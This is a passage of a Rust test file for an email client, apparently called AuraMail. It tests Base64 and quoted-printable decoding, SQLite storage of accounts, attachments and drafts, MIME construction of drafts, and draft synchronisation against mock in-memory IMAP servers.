    let dec_url = decode_transfer_encoded_payload(b64_url.as_bytes(), "base64").unwrap();
    assert_eq!(
        dec_url, binary_blob,
        "Base64 URL-safe doit être décodé fidèlement"
    );

    // e) STANDARD_NO_PAD
    let b64_unpadded = base64::engine::general_purpose::STANDARD_NO_PAD.encode(&binary_blob);
    let dec_unpadded = decode_transfer_encoded_payload(b64_unpadded.as_bytes(), "base64").unwrap();
    assert_eq!(
        dec_unpadded, binary_blob,
        "Base64 sans padding doit être décodé fidèlement"
    );

    // f) Payload vide
    let dec_empty = decode_transfer_encoded_payload(b"", "base64").unwrap();
    assert!(
        dec_empty.is_empty(),
        "Base64 vide doit renvoyer un vecteur vide sans erreur"
    );

    // 3. Test Quoted-Printable avec sauts de lignes doux variés et octets nuls
    let qp_stress = concat!(
        "Ligne 1 avec octet nul=00 et fin douce=\r\n",
        "Ligne 2 avec octet max=FF et saut LF=\n",
        "Ligne 3 avec egal =3D et retour chariot=0D=0A=\r\n",
        "Ligne finale."
    );
    let dec_qp = decode_transfer_encoded_payload(qp_stress.as_bytes(), "quoted-printable").unwrap();
    assert!(dec_qp.contains(&0x00), "QP doit préserver l'octet nul");
    assert!(dec_qp.contains(&0xFF), "QP doit préserver l'octet 0xFF");
    assert!(dec_qp.contains(&b'='), "QP doit préserver le symbole =");

    // 4. Résilience face à des payloads corrompus (pas de panic, renvoi d'une Err claire)
    let corrupt_b64 = b"Corrupted !?!?! ####### $$$$$$$$$$$$$$ %%%%%%%%%";
    let res = decode_transfer_encoded_payload(corrupt_b64, "base64");
    assert!(
        res.is_err(),
        "Un payload Base64 invalide doit renvoyer une Err et ne JAMAIS paniquer"
    );
}

#[test]
fn test_challenger_m2_database_persistence_and_orphan_cleanup_stress() {
    use crate::db_core::{delete_account_from_db, open_db, save_account_to_db, AccountRecord};
    use crate::db_queries::{get_attachment_location_for_download, get_threads_page_from_db};
    use rusqlite::params;

    let suffix = uuid::Uuid::new_v4().to_string();
    let acc_id1 = format!("acc_challenger_1_{suffix}");
    let acc_id2 = format!("acc_challenger_2_{suffix}");

    save_account_to_db(&AccountRecord {
        id: acc_id1.clone(),
        name: "Challenger Alpha".to_string(),
        email: format!("alpha_{suffix}@dom.fr"),
        provider: "generic".to_string(),
        imap_host: "127.0.0.1".to_string(),
        imap_port: 993,
        smtp_host: "127.0.0.1".to_string(),
        smtp_port: 587,
        auth_type: "password".to_string(),
        signature: "".to_string(),
    })
    .unwrap();

    save_account_to_db(&AccountRecord {
        id: acc_id2.clone(),
        name: "Challenger Beta".to_string(),
        email: format!("beta_{suffix}@dom.fr"),
        provider: "generic".to_string(),
        imap_host: "127.0.0.1".to_string(),
        imap_port: 993,
        smtp_host: "127.0.0.1".to_string(),
        smtp_port: 587,
        auth_type: "password".to_string(),
        signature: "".to_string(),
    })
    .unwrap();

    let conn = open_db().unwrap();

    let email1_id = format!("{acc_id1}:INBOX:msg-501");
    let email2_id = format!("{acc_id1}:INBOX:msg-502");
    let email3_id = format!("{acc_id2}:INBOX:msg-901");

    // Insertion emails
    for (eid, aid, subj, has_att) in [
        (&email1_id, &acc_id1, "Email 1", 1),
        (&email2_id, &acc_id1, "Email 2", 1),
        (&email3_id, &acc_id2, "Email 3 Beta", 1),
    ] {
        conn.execute(
            "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain, has_attachments)
             VALUES (?1, ?2, 'INBOX', ?1, ?1, 'Exp', 'exp@dom.fr', 'dest@dom.fr', ?3, '2026-11-05 11:00:00', 'Corps', ?4)",
            params![eid, aid, subj, has_att],
        ).unwrap();
    }

    // Insertion de 3 pièces jointes sur email 1 (2 régulières, 1 inline)
    conn.execute(
        "INSERT INTO email_attachments (id, email_id, account_id, part_id, filename, mime_type, size, is_inline, transfer_encoding)
         VALUES (?1, ?2, ?3, '2', 'doc1.pdf', 'application/pdf', 1000, 0, 'base64')",
        params![format!("{email1_id}:2"), email1_id, acc_id1],
    ).unwrap();
    conn.execute(
        "INSERT INTO email_attachments (id, email_id, account_id, part_id, filename, mime_type, size, is_inline, transfer_encoding)
         VALUES (?1, ?2, ?3, '3', 'doc2.zip', 'application/zip', 2000, 0, 'base64')",
        params![format!("{email1_id}:3"), email1_id, acc_id1],
    ).unwrap();
    conn.execute(
        "INSERT INTO email_attachments (id, email_id, account_id, part_id, filename, mime_type, size, is_inline, transfer_encoding)
         VALUES (?1, ?2, ?3, '1.2', 'inline_img.png', 'image/png', 500, 1, 'base64')",
        params![format!("{email1_id}:1.2"), email1_id, acc_id1],
    ).unwrap();

    // Insertion d'1 pièce jointe sur email 3 (compte Beta)
    conn.execute(
        "INSERT INTO email_attachments (id, email_id, account_id, part_id, filename, mime_type, size, is_inline, transfer_encoding)
         VALUES (?1, ?2, ?3, '2', 'beta_file.pdf', 'application/pdf', 3000, 0, 'base64')",
        params![format!("{email3_id}:2"), email3_id, acc_id2],
    ).unwrap();

    // 1. Résolution de get_attachment_location_for_download
    let loc1 =
        get_attachment_location_for_download(&acc_id1, &email1_id, &format!("{email1_id}:2"))
            .expect("Résolution de la pièce jointe par son ID complet");
    assert_eq!(loc1.0, acc_id1);
    assert_eq!(loc1.1, "INBOX");
    assert_eq!(loc1.2, 501, "L'UID IMAP 501 doit être extrait de :msg-501");
    assert_eq!(loc1.3, "2", "Le part_id '2' doit être résolu");
    assert_eq!(loc1.4, "base64");

    // Résolution via part_id et message_id
    let loc2 = get_attachment_location_for_download(&acc_id1, &email1_id, "3")
        .expect("Résolution par part_id composite");
    assert_eq!(loc2.2, 501);
    assert_eq!(loc2.3, "3");

    // 2. Vérification que get_threads_page_from_db exclut les inline
    let (threads, _) = get_threads_page_from_db(&acc_id1, "INBOX", "", None).unwrap();
    let t1 = threads.iter().find(|t| t.id == email1_id).unwrap();
    let msg1 = t1.conversation.first().unwrap();
    assert_eq!(
        msg1.attachments.len(),
        2,
        "Seules les 2 pièces non-inline doivent figurer dans la conversation"
    );
    assert!(msg1
        .attachments
        .iter()
        .all(|a| a.filename != "inline_img.png"));

    // 3. Test de suppression en cascade lors de la suppression de l'email 1
    conn.execute("DELETE FROM emails WHERE id = ?1", params![email1_id])
        .unwrap();
    let count1: i64 = conn
        .query_row(
            "SELECT count(*) FROM email_attachments WHERE email_id = ?1",
            params![email1_id],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(
        count1, 0,
        "Toutes les pièces jointes d'email1 doivent être effacées par trigger cascade"
    );

    // La pièce de l'email 3 (compte 2) doit être intacte
    let count_beta: i64 = conn
        .query_row(
            "SELECT count(*) FROM email_attachments WHERE email_id = ?1",
            params![email3_id],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(
        count_beta, 1,
        "La pièce jointe du compte Beta ne doit pas être affectée"
    );

    // 4. Nettoyage de compte complet via delete_account_from_db
    delete_account_from_db(&acc_id2).unwrap();
    let count_beta_after: i64 = conn
        .query_row(
            "SELECT count(*) FROM email_attachments WHERE account_id = ?1",
            params![acc_id2],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(
        count_beta_after, 0,
        "delete_account_from_db doit purger toutes les pièces jointes de ce compte"
    );

    // Cleanup account 1
    delete_account_from_db(&acc_id1).unwrap();
}

#[test]
fn test_draft_persistence_with_remote_fields_and_conflict_resolution() {
    use crate::db_core::{
        delete_draft_db, get_draft_by_id, list_drafts_db, open_db, save_draft_db,
        update_draft_remote_sync_db,
    };
    use rusqlite::params;

    let suffix = uuid::Uuid::new_v4().to_string();
    let account_id = format!("acc_draft_test_{suffix}");
    let conn = open_db().expect("Database connection must succeed");

    // 1. Initial save of a draft without remote sync yet
    let draft_id = save_draft_db(
        &account_id,
        None,
        "recipient@example.com",
        Some("cc@example.com"),
        Some("bcc@example.com"),
        "Objet du brouillon initial",
        "Corps du brouillon initial",
        Some("<p>Corps du brouillon initial</p>"),
        Some(r#"[{"filename":"notes.pdf","mime_type":"application/pdf","data_base64":"AQID","size":3}]"#),
        None,
        None,
    )
    .expect("save_draft_db must return a draft ID");

    assert!(!draft_id.is_empty());

    // 2. Simulate IMAP sync updating remote_uid, remote_folder, and message_id
    let remote_uid: u32 = 4096;
    let remote_folder = "[Gmail]/Brouillons";
    let message_id = format!("<draft-{draft_id}@auramail.local>");

    let updated = update_draft_remote_sync_db(
        &draft_id,
        Some(remote_uid),
        Some(remote_folder),
        Some(&message_id),
    )
    .expect("update_draft_remote_sync_db must succeed");
    assert!(
        updated,
        "update_draft_remote_sync_db should return true for existing draft"
    );

    // 3. Verify retrieval via get_draft_by_id
    let single = get_draft_by_id(&draft_id)
        .expect("get_draft_by_id must succeed")
        .expect("Draft must exist");
    assert_eq!(single.id, draft_id);
    assert_eq!(single.to, "recipient@example.com");
    assert_eq!(single.cc.as_deref(), Some("cc@example.com"));
    assert_eq!(single.bcc.as_deref(), Some("bcc@example.com"));
    assert_eq!(single.subject, "Objet du brouillon initial");
    assert_eq!(single.body, "Corps du brouillon initial");
    assert_eq!(
        single.body_html.as_deref(),
        Some("<p>Corps du brouillon initial</p>")
    );
    assert_eq!(single.remote_uid, Some(4096));
    assert_eq!(single.remote_folder.as_deref(), Some("[Gmail]/Brouillons"));
    assert_eq!(single.message_id.as_deref(), Some(message_id.as_str()));
    assert_eq!(single.attachments.as_ref().map(|a| a.len()), Some(1));

    // 4. Verify retrieval via list_drafts_db
    let drafts = list_drafts_db(&account_id).expect("list_drafts_db must succeed");
    let found = drafts
        .iter()
        .find(|d| d.id == draft_id)
        .expect("Draft must be present");
    assert_eq!(found.to, "recipient@example.com");
    assert_eq!(found.remote_uid, Some(4096));
    assert_eq!(found.remote_folder.as_deref(), Some("[Gmail]/Brouillons"));
    assert_eq!(found.message_id.as_deref(), Some(message_id.as_str()));

    // 5. Test conflict resolution: editing the draft with the same draft_id must UPDATE, not duplicate
    // and remote_uid, remote_folder, message_id must be PRESERVED via COALESCE
    let updated_id = save_draft_db(
        &account_id,
        Some(draft_id.clone()),
        "recipient@example.com",
        Some("cc@example.com"),
        Some("bcc@example.com"),
        "Objet mis à jour",
        "Corps mis à jour",
        Some("<p>Corps mis à jour</p>"),
        None,
        None,
        None,
    )
    .expect("Updating draft with existing draft_id must succeed");

    assert_eq!(updated_id, draft_id);

    let draft_after_edit = get_draft_by_id(&draft_id).unwrap().unwrap();
    assert_eq!(draft_after_edit.subject, "Objet mis à jour");
    assert_eq!(draft_after_edit.body, "Corps mis à jour");
    assert_eq!(
        draft_after_edit.remote_uid,
        Some(4096),
        "remote_uid must be preserved across edits"
    );
    assert_eq!(
        draft_after_edit.remote_folder.as_deref(),
        Some("[Gmail]/Brouillons")
    );
    assert_eq!(
        draft_after_edit.message_id.as_deref(),
        Some(message_id.as_str())
    );

    let drafts_after_edit = list_drafts_db(&account_id).expect("list_drafts_db must succeed");
    assert_eq!(
        drafts_after_edit.len(),
        1,
        "There must still be exactly 1 draft"
    );

    // 6. Test deletion
    delete_draft_db(&draft_id).expect("delete_draft_db must succeed");
    let drafts_after_delete = list_drafts_db(&account_id).expect("list_drafts_db must succeed");
    assert_eq!(drafts_after_delete.len(), 0, "Draft must be deleted");
    let deleted_single = get_draft_by_id(&draft_id).expect("get_draft_by_id must succeed");
    assert!(
        deleted_single.is_none(),
        "Deleted draft must not be returned"
    );
}

#[test]
fn test_draft_mime_construction_empty_to_and_keep_bcc() {
    use crate::net_mail::{build_draft_mime_message, OutgoingAttachment};
    use base64::Engine as _;
    use mail_parser::MimeHeaders;

    // 1. Construct a draft with empty To, but with Cc and Bcc
    let from = "sender@example.com";
    let to: Option<&str> = None; // Empty recipient!
    let cc = Some("team@example.com");
    let bcc = Some("supervisor@example.com");
    let subject = "Brouillon en cours de réflexion";
    let body = "Texte du brouillon avant attribution du destinataire.";
    let body_html = Some("<p>Texte du brouillon avant attribution du destinataire.</p>");
    let draft_msg_id = format!("<draft-test-{}@auramail.local>", uuid::Uuid::new_v4());

    let (raw_mime, final_id) = build_draft_mime_message(
        from,
        to,
        subject,
        body,
        None,
        cc,
        bcc,
        None,
        body_html,
        Some(&draft_msg_id),
    )
    .expect("Building draft MIME message with empty 'to' must succeed");

    assert_eq!(final_id, draft_msg_id);

    // 2. Parse generated MIME bytes with mail-parser
    let parsed = mail_parser::MessageParser::default()
        .parse(&raw_mime)
        .expect("Generated draft MIME bytes must be valid RFC 5322");

    assert_eq!(parsed.subject(), Some("Brouillon en cours de réflexion"));
    assert_eq!(
        parsed.message_id(),
        Some(draft_msg_id.trim_matches(['<', '>']))
    );

    // Verify Cc
    let cc_list = parsed.cc().expect("Cc header must be present");
    assert!(cc_list
        .iter()
        .any(|c| c.address() == Some("team@example.com")));

    // Verify Bcc is preserved via .keep_bcc()
    let bcc_list = parsed.bcc().expect("Bcc header must be retained in drafts");
    assert!(bcc_list
        .iter()
        .any(|b| b.address() == Some("supervisor@example.com")));

    // Verify Body
    let text_body = parsed
        .body_text(0)
        .expect("Plain text body must be present");
    assert!(text_body.contains("Texte du brouillon avant attribution"));
    let html_body = parsed.body_html(0).expect("HTML body must be present");
    assert!(html_body.contains("<p>Texte du brouillon avant attribution"));

    // 3. Construct a draft with attachment
    let sample_attachment = OutgoingAttachment {
        filename: "presentation.pdf".to_string(),
        mime_type: "application/pdf".to_string(),
        data_base64: base64::engine::general_purpose::STANDARD
            .encode(b"%PDF-1.4 dummy binary content"),
    };

    let (raw_mime_att, _) = build_draft_mime_message(
        from,
        Some("alex@example.com"),
        "Brouillon avec PJ",
        "Voir PJ.",
        None,
        None,
        None,
        Some(&[sample_attachment]),
        None,
        None,
    )
    .expect("Building draft with attachment must succeed");

    let parsed_att = mail_parser::MessageParser::default()
        .parse(&raw_mime_att)
        .expect("Must parse MIME with attachment");
    assert_eq!(
        parsed_att.attachment_count(),
        1,
        "Must contain 1 attachment"
    );
    let att = parsed_att
        .attachments()
        .next()
        .expect("Attachment part must exist");
    assert_eq!(att.attachment_name(), Some("presentation.pdf"));
    assert_eq!(att.contents(), b"%PDF-1.4 dummy binary content");
}

#[tokio::test]
async fn test_simulated_imap_draft_append_and_uid_discovery_replacement() {
    use std::sync::{Arc, Mutex};
    use tokio::io::{AsyncBufReadExt, AsyncWriteExt, BufReader};

    let command_log = Arc::new(Mutex::new(Vec::<String>::new()));
    let (client_stream, server_stream) = tokio::io::duplex(64 * 1024);

    let server_log = Arc::clone(&command_log);
    tokio::spawn(async move {
        let (reader, mut writer) = tokio::io::split(server_stream);
        let mut reader = BufReader::new(reader);
        writer
            .write_all(b"* OK AuraMail draft simulation server ready\r\n")
            .await
            .unwrap();

        let mut line = String::new();
        let mut next_uid = 100u32;
        let mut last_appended_uid = 0u32;
        let mut deleted_uids = std::collections::HashSet::new();

        while reader.read_line(&mut line).await.unwrap_or(0) > 0 {
            let request = line.trim_end_matches(['\r', '\n']).to_owned();
            line.clear();
            let Some((tag, command)) = request.split_once(' ') else {
                continue;
            };
            server_log.lock().unwrap().push(command.to_owned());
            let upper = command.to_ascii_uppercase();

            if upper.starts_with("LOGIN ") {
                writer
                    .write_all(format!("{tag} OK authenticated\r\n").as_bytes())
                    .await
                    .unwrap();
            } else if upper.starts_with("SELECT ") {
                writer.write_all(format!("* FLAGS (\\Answered \\Flagged \\Deleted \\Seen \\Draft)\r\n* 1 EXISTS\r\n* OK [UIDVALIDITY 888] UIDs valid\r\n* OK [UIDNEXT {next_uid}] Next UID\r\n{tag} OK [READ-WRITE] SELECT completed\r\n").as_bytes()).await.unwrap();
            } else if upper.starts_with("APPEND ") {
                assert!(
                    upper.contains("\\DRAFT"),
                    "APPEND must specify \\Draft flag"
                );
                assert!(upper.contains("\\SEEN"), "APPEND must specify \\Seen flag");

                writer
                    .write_all(b"+ Ready for literal data\r\n")
                    .await
                    .unwrap();
                writer.flush().await.unwrap();

                let mut literal_buf = Vec::new();
                reader.read_until(b'\n', &mut literal_buf).await.unwrap();

                last_appended_uid = next_uid;
                next_uid += 1;
                writer
                    .write_all(
                        format!(
                            "{tag} OK [APPENDUID 888 {last_appended_uid}] APPEND completed\r\n"
                        )
                        .as_bytes(),
                    )
                    .await
                    .unwrap();
            } else if upper.starts_with("UID SEARCH ") {
                let active_uid = if deleted_uids.contains(&last_appended_uid) {
                    0
                } else {
                    last_appended_uid
                };
                if active_uid > 0 {
                    writer
                        .write_all(
                            format!("* SEARCH {active_uid}\r\n{tag} OK SEARCH completed\r\n")
                                .as_bytes(),
                        )
                        .await
                        .unwrap();
                } else {
                    writer
                        .write_all(format!("* SEARCH\r\n{tag} OK SEARCH completed\r\n").as_bytes())
                        .await
                        .unwrap();
                }
            } else if upper.starts_with("UID STORE ") {
                assert!(
                    upper.contains("\\DELETED"),
                    "UID STORE must mark \\Deleted flag"
                );
                let parts: Vec<&str> = command.split_whitespace().collect();
                if let Ok(uid) = parts[2].parse::<u32>() {
                    deleted_uids.insert(uid);
                }
                writer
                    .write_all(format!("{tag} OK STORE completed\r\n").as_bytes())
                    .await
                    .unwrap();
            } else if upper.starts_with("UID EXPUNGE ") || upper == "EXPUNGE" {
                writer
                    .write_all(format!("{tag} OK EXPUNGE completed\r\n").as_bytes())
                    .await
                    .unwrap();
            } else if upper == "LOGOUT" {
                writer
                    .write_all(
                        format!("* BYE logging out\r\n{tag} OK LOGOUT completed\r\n").as_bytes(),
                    )
                    .await
                    .unwrap();
                break;
            } else {
                writer
                    .write_all(format!("{tag} BAD unsupported\r\n").as_bytes())
                    .await
                    .unwrap();
            }
            writer.flush().await.unwrap();
        }
    });

    let client = async_imap::Client::new(client_stream);
    let mut session = client.login("test@auramail.local", "secret").await.unwrap();

    // 1. Append first draft version
    let draft_msg_id = format!("<draft-unit-{}@auramail.local>", uuid::Uuid::new_v4());
    let raw_draft = format!("From: test@auramail.local\r\nSubject: Brouillon v1\r\nMessage-ID: {}\r\n\r\nContenu v1\r\n", draft_msg_id);

    session
        .append(
            "Drafts",
            Some("(\\Draft \\Seen)"),
            None,
            raw_draft.as_bytes(),
        )
        .await
        .unwrap();
    session.select("Drafts").await.unwrap();
    let uids = session
        .uid_search(format!("HEADER Message-ID \"{}\"", draft_msg_id))
        .await
        .unwrap();
    let first_uid = uids
        .into_iter()
        .max()
        .expect("First draft UID must be found");
    assert_eq!(first_uid, 100);

    // 2. Append updated draft version (simulating second auto-save) and replace first version
    let updated_msg_id = format!("<draft-unit-{}@auramail.local>", uuid::Uuid::new_v4());
    let raw_draft_v2 = format!("From: test@auramail.local\r\nSubject: Brouillon v2\r\nMessage-ID: {}\r\n\r\nContenu v2\r\n", updated_msg_id);

    session
        .append(
            "Drafts",
            Some("(\\Draft \\Seen)"),
            None,
            raw_draft_v2.as_bytes(),
        )
        .await
        .unwrap();
    let uids_v2 = session
        .uid_search(format!("HEADER Message-ID \"{}\"", updated_msg_id))
        .await
        .unwrap();
    let second_uid = uids_v2
        .into_iter()
        .max()
        .expect("Second draft UID must be found");
    assert_eq!(second_uid, 101);

    // Delete old version
    let _ = session
        .uid_store(first_uid.to_string(), "+FLAGS.SILENT (\\Deleted)")
        .await;
    let _ = session.expunge().await;

    session.logout().await.unwrap();

    let logs = command_log.lock().unwrap().clone();
    assert!(logs.iter().any(|c| c
        .to_uppercase()
        .starts_with("APPEND \"DRAFTS\" (\\DRAFT \\SEEN)")));
    assert!(logs.iter().any(|c| c.contains("+FLAGS.SILENT (\\Deleted)")));
    assert!(logs
        .iter()
        .any(|c| c.to_uppercase() == "EXPUNGE" || c.to_uppercase().starts_with("UID EXPUNGE")));
}

#[tokio::test]
async fn test_atomic_draft_cleanup_on_smtp_send() {
    use crate::db_core::{
        delete_draft_db, get_draft_by_id, list_drafts_db, open_db, purge_draft_ghost_emails,
        save_draft_db,
    };
    use rusqlite::params;
    use std::sync::{Arc, Mutex};
    use tokio::io::{AsyncBufReadExt, AsyncWriteExt, BufReader};

    let suffix = uuid::Uuid::new_v4().to_string();
    let account_id = format!("acc_send_test_{suffix}");
    let conn = open_db().expect("Database connection must succeed");

    // 1. Prepare draft in local SQLite
    let draft_id = save_draft_db(
        &account_id,
        None,
        "friend@example.com",
        None,
        None,
        "Message prêt à être envoyé",
        "Bonjour, voici mon email final.",
        None,
        None,
        None,
        None,
    )
    .expect("save_draft_db must succeed");

    let remote_uid: i64 = 777;
    let remote_folder = "Drafts";
    let message_id = format!("<draft-send-{}@auramail.local>", suffix);

    conn.execute(
        "UPDATE drafts SET remote_uid = ?1, remote_folder = ?2, message_id = ?3 WHERE id = ?4",
        params![remote_uid, remote_folder, message_id, draft_id],
    )
    .expect("Updating remote sync columns on drafts must succeed");

    // Also simulate cached entry in emails table
    let email_cache_id = format!("{account_id}:Drafts:msg-777");
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
         VALUES (?1, ?2, 'Drafts', ?3, ?1, 'Moi', 'test@example.com', 'friend@example.com', 'Message prêt à être envoyé', '2026-11-05 12:00:00', 'Corps')",
        params![email_cache_id, account_id, message_id],
    )
    .expect("Inserting draft into emails cache must succeed");

    // 2. Setup mock IMAP server for cleanup
    let command_log = Arc::new(Mutex::new(Vec::<String>::new()));
    let (client_stream, server_stream) = tokio::io::duplex(32 * 1024);
    let server_log = Arc::clone(&command_log);

    tokio::spawn(async move {
        let (reader, mut writer) = tokio::io::split(server_stream);
        let mut reader = BufReader::new(reader);
        writer.write_all(b"* OK Ready\r\n").await.unwrap();

        let mut line = String::new();
        while reader.read_line(&mut line).await.unwrap_or(0) > 0 {
            let request = line.trim_end_matches(['\r', '\n']).to_owned();
            line.clear();
            let Some((tag, command)) = request.split_once(' ') else {
                continue;
            };
            server_log.lock().unwrap().push(command.to_owned());
            let upper = command.to_ascii_uppercase();

            if upper.starts_with("LOGIN ") {
                writer
                    .write_all(format!("{tag} OK authenticated\r\n").as_bytes())
                    .await
                    .unwrap();
            } else if upper.starts_with("SELECT ") {
                writer
                    .write_all(
                        format!(
                            "* 1 EXISTS\r\n* OK [UIDVALIDITY 1]\r\n{tag} OK SELECT completed\r\n"
                        )
                        .as_bytes(),
                    )
                    .await
                    .unwrap();
            } else if upper.starts_with("UID STORE ") {
                assert!(upper.contains("777"), "Must target UID 777");
                assert!(upper.contains("\\DELETED"), "Must mark \\Deleted");
                writer
                    .write_all(format!("{tag} OK STORE completed\r\n").as_bytes())
                    .await
                    .unwrap();
            } else if upper.starts_with("UID EXPUNGE ") || upper == "EXPUNGE" {
                writer
                    .write_all(format!("{tag} OK EXPUNGE completed\r\n").as_bytes())
                    .await
                    .unwrap();
            } else if upper == "LOGOUT" {
                writer
                    .write_all(format!("{tag} OK LOGOUT completed\r\n").as_bytes())
                    .await
                    .unwrap();
                break;
            }
            writer.flush().await.unwrap();
        }
    });

    let client = async_imap::Client::new(client_stream);
    let mut session = client.login("test@auramail.local", "secret").await.unwrap();

    // 3. Execute atomic cleanup logic
    let draft_meta = get_draft_by_id(&draft_id).unwrap().unwrap();
    assert_eq!(draft_meta.remote_uid, Some(777));

    // a) Delete from SQLite drafts table
    delete_draft_db(&draft_id).unwrap();

    // b) Delete remote IMAP message
    if let (Some(uid), Some(folder)) = (draft_meta.remote_uid, draft_meta.remote_folder.as_ref()) {
        session.select(folder).await.unwrap();
        let _ = session
            .uid_store(uid.to_string(), "+FLAGS.SILENT (\\Deleted)")
            .await;
        let _ = session.expunge().await;
    }

    // c) Delete ghost entry from emails cache
    purge_draft_ghost_emails(
        &account_id,
        draft_meta.message_id.as_deref(),
        draft_meta.remote_folder.as_deref(),
        draft_meta.remote_uid,
    )
    .unwrap();

    session.logout().await.unwrap();

    // 4. Assertions
    let remaining_drafts = list_drafts_db(&account_id).unwrap();
    assert!(
        remaining_drafts.is_empty(),
        "Local SQLite draft must be deleted"
    );

    let ghost_count: i64 = conn
        .query_row(
            "SELECT count(*) FROM emails WHERE id = ?1",
            params![email_cache_id],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(
        ghost_count, 0,
        "Cached draft in emails table must be expunged"
    );

    let logs = command_log.lock().unwrap().clone();
    assert!(logs
        .iter()
        .any(|c| c.contains("UID STORE 777 +FLAGS.SILENT (\\Deleted)")));
    assert!(logs
        .iter()
        .any(|c| c == "EXPUNGE" || c.starts_with("UID EXPUNGE")));
}

#[test]
fn test_draft_edge_cases_and_multi_account_isolation() {
    use crate::db_core::{
        delete_draft_db, get_draft_by_id, list_drafts_db, open_db, purge_draft_ghost_emails,
        save_draft_db, update_draft_remote_sync_db,
    };
    use crate::net_mail::build_draft_mime_message;
    use rusqlite::params;

    // 1. Completely empty recipients (no To, no Cc, no Bcc)
    let from = "me@auramail.local";
    let (mime_bytes, msg_id) = build_draft_mime_message(
        from,
        None,
        "Idées spontanées",
        "Corps sans destinataire",
        None,
        None,
        None,
        None,
        None,
        None,
    )
    .expect("Building draft MIME with 0 recipients must succeed via dummy envelope");

    let parsed = mail_parser::MessageParser::default()
        .parse(&mime_bytes)
        .expect("MIME must parse");
    assert_eq!(parsed.subject(), Some("Idées spontanées"));
    assert!(
        parsed.to().is_none(),
        "Draft with no recipients must have no To header in serialized MIME"
    );

    // 2. Multi-account isolation
    let suffix = uuid::Uuid::new_v4().to_string();
    let acc_1 = format!("acc_iso1_{suffix}");
    let acc_2 = format!("acc_iso2_{suffix}");

    let draft_1 = save_draft_db(
        &acc_1,
        None,
        "",
        None,
        None,
        "Sujet Compte 1",
        "Corps Compte 1",
        None,
        None,
        None,
        None,
    )
    .expect("Saving empty-to draft must succeed");

    let draft_2 = save_draft_db(
        &acc_2,
        None,
        "friend@example.com",
        None,
        None,
        "Sujet Compte 2",
        "Corps Compte 2",
        None,
        None,
        None,
        None,
    )
    .expect("Saving draft 2 must succeed");

    let list_acc1 = list_drafts_db(&acc_1).unwrap();
    assert!(list_acc1.iter().any(|d| d.id == draft_1));
    assert!(!list_acc1.iter().any(|d| d.id == draft_2));

    let list_acc2 = list_drafts_db(&acc_2).unwrap();
    assert!(!list_acc2.iter().any(|d| d.id == draft_1));
    assert!(list_acc2.iter().any(|d| d.id == draft_2));

    let list_unified = list_drafts_db("UNIFIED").unwrap();
    assert!(list_unified.iter().any(|d| d.id == draft_1));
    assert!(list_unified.iter().any(|d| d.id == draft_2));

    // 3. update_draft_remote_sync_db on non-existent draft
    let fake_id = format!("non-existent-{}", uuid::Uuid::new_v4());
    let res =
        update_draft_remote_sync_db(&fake_id, Some(999), Some("Drafts"), Some("<msg@id>")).unwrap();
    assert!(!res, "Updating non-existent draft must return false");

    // 4. purge_draft_ghost_emails with explicit UID and message_id
    let conn = open_db().unwrap();
    let ghost_msg_id = format!("<ghost-{}@auramail.local>", suffix);
    let ghost_email_id = format!("{acc_1}:Drafts:msg-8888");
    conn.execute(
        "INSERT INTO emails (id, account_id, folder, message_id, thread_id, from_name, from_address, to_addresses, subject, date, body_plain)
         VALUES (?1, ?2, 'Drafts', ?3, ?1, 'Moi', 'me@auramail.local', 'dest@ex.com', 'Ghost draft', '2026-11-05 12:00:00', 'Corps')",
        params![ghost_email_id, acc_1, ghost_msg_id],
    )
    .unwrap();

    let purged =
        purge_draft_ghost_emails(&acc_1, Some(&ghost_msg_id), Some("Drafts"), Some(8888)).unwrap();
    assert!(purged >= 1, "Must purge at least 1 ghost email");

    let remaining_ghost: i64 = conn
        .query_row(
            "SELECT count(*) FROM emails WHERE id = ?1",
            params![ghost_email_id],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(remaining_ghost, 0, "Ghost email must be completely removed");

    // Cleanup drafts
    delete_draft_db(&draft_1).unwrap();
    delete_draft_db(&draft_2).unwrap();
}
